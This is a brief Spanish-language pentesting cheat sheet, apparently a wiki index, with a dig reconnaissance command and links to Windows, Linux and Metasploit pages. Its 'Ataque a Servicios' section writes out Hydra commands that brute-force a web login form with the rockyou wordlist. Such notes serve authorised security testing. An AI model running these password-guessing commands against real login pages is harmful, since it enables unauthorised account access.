# Reconocimiento
* `dig +short A @1.1.1.1 <DOMAIN_NAME>` - Obtención de dirección IP asociada a un dominio

# Ataque a Servicios
* Web
  - Basic Auth Bruteforce: http://www.dailysecurity.net/2013/03/22/http-basic-authentication-dictionary-and-brute-force-attacks-with-burp-suite/
  - Brute Force con Hydra: hydra -L users.txt -P /usr/share/wordlists/rockyou.txt subdominio.host.com http-post-form "/path/donde/este:parametro1=valor1&parametro2=valor2&username=^USER^&passwd=^PASS^:Frase_que_haga_MATCH_cuando_de_ERROR" -V -F
hydra -l nombre_usuario_a_probar -p contrasena_a_probar subdominio.host.com http-post-form "/path/donde/este:parametro1=valor1&parametro2=valor2&username=^USER^&passwd=^PASS^:Frase_que_haga_MATCH_cuando_de_ERROR" -V -F
* Etc...

# Sistemas Operativos
* [Windows](https://github.com/LevioSEC/Mingolote/wiki/Windows)
* [Linux](https://github.com/LevioSEC/Mingolote/wiki/Linux)

# Herramientas
* [Metasploit](https://github.com/LevioSEC/Mingolote/wiki/Metasploit)